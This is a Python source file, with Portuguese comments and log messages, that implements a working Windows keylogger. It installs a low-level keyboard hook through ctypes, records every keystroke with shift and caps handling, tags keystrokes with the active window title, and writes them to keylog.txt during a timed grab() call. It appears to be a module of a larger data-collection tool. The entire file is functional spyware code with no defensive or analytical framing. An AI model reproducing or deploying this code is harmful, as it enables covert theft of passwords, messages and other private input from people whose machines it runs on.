"""Keylogger por hook de baixo nível (WH_KEYBOARD_LL) — ctypes puro, com título da janela ativa."""

import ctypes
import os
import threading
import time
from ctypes import wintypes
from datetime import datetime, timezone

from .util import log

user32 = ctypes.windll.user32

WH_KEYBOARD_LL = 13
HC_ACTION = 0
WM_KEYDOWN, WM_KEYUP = 0x0100, 0x0101
WM_SYSKEYDOWN, WM_SYSKEYUP = 0x0104, 0x0105
PM_REMOVE = 0x0001
VK_SHIFT, VK_CAPITAL = 0x10, 0x14


class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", wintypes.DWORD),
        ("scanCode", wintypes.DWORD),
        ("flags", wintypes.DWORD),
        ("time", wintypes.DWORD),
        ("dwExtraInfo", ctypes.c_size_t),
    ]


HOOKPROC = ctypes.WINFUNCTYPE(ctypes.c_ssize_t, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM)

user32.SetWindowsHookExW.argtypes = [ctypes.c_int, HOOKPROC, ctypes.c_void_p, wintypes.DWORD]
user32.SetWindowsHookExW.restype = ctypes.c_void_p
user32.CallNextHookEx.argtypes = [ctypes.c_void_p, ctypes.c_int, wintypes.WPARAM, wintypes.LPARAM]
user32.CallNextHookEx.restype = ctypes.c_ssize_t
user32.UnhookWindowsHookEx.argtypes = [ctypes.c_void_p]
user32.GetForegroundWindow.restype = ctypes.c_void_p
user32.GetWindowTextW.argtypes = [ctypes.c_void_p, wintypes.LPWSTR, ctypes.c_int]

SHIFTED = {
    "1": "!", "2": "@", "3": "#", "4": "$", "5": "%", "6": "^", "7": "&",
    "8": "*", "9": "(", "0": ")", "-": "_", "=": "+", "[": "{", "]": "}",
    ";": ":", "'": '"', ",": "<", ".": ">", "/": "?", "\\": "|", "`": "~",
}

NAMED = {
    0x08: "[BACK]", 0x09: "[TAB]", 0x0D: "[ENTER]", 0x1B: "[ESC]", 0x20: " ",
    0x21: "[PGUP]", 0x22: "[PGDN]", 0x23: "[END]", 0x24: "[HOME]",
    0x25: "[LEFT]", 0x26: "[UP]", 0x27: "[RIGHT]", 0x28: "[DOWN]",
    0x2C: "[PRTSC]", 0x2D: "[INS]", 0x2E: "[DEL]", 0x5B: "[WIN]", 0x5C: "[WIN]",
    0x5D: "[MENU]", 0x90: "[NUMLK]", 0x91: "[SCRLK]",
}


def _title() -> str:
    hwnd = user32.GetForegroundWindow()
    if not hwnd:
        return ""
    buf = ctypes.create_unicode_buffer(512)
    user32.GetWindowTextW(hwnd, buf, 512)
    return buf.value.strip()


def _shifted() -> bool:
    return bool(user32.GetAsyncKeyState(VK_SHIFT) & 0x8000)


def _caps() -> bool:
    return bool(user32.GetKeyState(VK_CAPITAL) & 1)


def _translate(vk: int) -> str:
    if vk in NAMED:
        return NAMED[vk]
    if 0x41 <= vk <= 0x5A:
        ch = chr(vk)
        return ch.lower() if _shifted() ^ _caps() else ch
    if 0x30 <= vk <= 0x39:
        ch = chr(vk)
        return SHIFTED.get(ch, ch) if _shifted() else ch
    if 0x60 <= vk <= 0x69:
        return str(vk - 0x60)
    if 0x70 <= vk <= 0x87:
        return f"[F{vk - 0x6F}]"
    if 32 <= vk < 127:
        ch = chr(vk)
        return SHIFTED.get(ch, ch) if _shifted() else ch
    return ""


class _Session:
    def __init__(self, path: str, flush_after: float = 1.5):
        self.path = path
        self.flush_after = flush_after
        self.lines = 0
        self._stop = threading.Event()
        self._hook = None
        self._thread = None
        self._buf = []
        self._title = ""
        self._last = time.time()
        self._lock = threading.Lock()
        self._proc = HOOKPROC(self._on_key)

    def _flush(self, force: bool = False) -> None:
        with self._lock:
            if not self._buf:
                return
            if not force and time.time() - self._last < self.flush_after:
                return
            chunk = "".join(self._buf)
            self._buf = []
            self._last = time.time()
        try:
            os.makedirs(os.path.dirname(self.path), exist_ok=True)
            with open(self.path, "a", encoding="utf-8", errors="replace") as f:
                f.write(chunk)
            self.lines += chunk.count("\n")
        except Exception as e:
            log(f"! keylogger escrita: {e}")

    def _header(self, title: str) -> None:
        stamp = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
        with self._lock:
            self._buf.append(f"\n\n===== [{stamp}] {title or '(sem título)'} =====\n")

    def _on_key(self, n_code, w_param, l_param):
        if n_code == HC_ACTION and w_param in (WM_KEYDOWN, WM_SYSKEYDOWN):
            try:
                kb = ctypes.cast(l_param, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
                title = _title()
                if title != self._title:
                    self._title = title
                    self._header(title)
                ch = _translate(kb.vkCode)
                if ch:
                    with self._lock:
                        self._buf.append(ch)
                self._flush()
            except Exception:
                pass
        return user32.CallNextHookEx(self._hook, n_code, w_param, l_param)

    def _run(self) -> None:
        self._hook = user32.SetWindowsHookExW(WH_KEYBOARD_LL, self._proc, None, 0)
        if not self._hook:
            log("! keylogger: SetWindowsHookEx falhou")
            self._stop.set()
            return
        msg = wintypes.MSG()
        while not self._stop.is_set():
            while user32.PeekMessageW(ctypes.byref(msg), None, 0, 0, PM_REMOVE):
                user32.TranslateMessage(ctypes.byref(msg))
                user32.DispatchMessageW(ctypes.byref(msg))
            time.sleep(0.02)
        user32.UnhookWindowsHookEx(self._hook)

    def start(self) -> None:
        self._header("sessão iniciada")
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()

    def stop(self, timeout: float = 5.0) -> None:
        self._stop.set()
        if self._thread:
            self._thread.join(timeout)
        self._flush(force=True)


def grab(out: str, seconds: int = 45) -> None:
    os.makedirs(out, exist_ok=True)
    session = _Session(os.path.join(out, "keylog.txt"))
    try:
        session.start()
        time.sleep(max(1, int(seconds)))
    finally:
        session.stop()
    log(f"+ keylogger: {session.lines} linhas")